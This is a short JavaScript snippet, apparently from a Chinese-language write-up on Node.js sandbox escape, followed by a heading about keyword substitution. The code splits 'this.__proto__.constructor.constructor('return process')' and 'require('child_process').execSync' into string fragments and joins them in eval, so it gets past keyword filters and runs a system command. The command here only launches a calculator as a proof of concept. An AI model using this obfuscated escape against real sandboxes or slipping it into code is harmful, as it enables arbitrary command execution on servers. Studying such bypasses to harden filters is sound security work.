```
var a='th';
var b='is.__pr';
var c='oto__.constru';
var d='ctor.constru';
var e="ctor('return proc";
var f="ess')().mainModule.require('child_pro";
var g="cess').execSync('calc')";
eval(a.concat(b,c,d,e,f,g));
```

### 关键词的替代
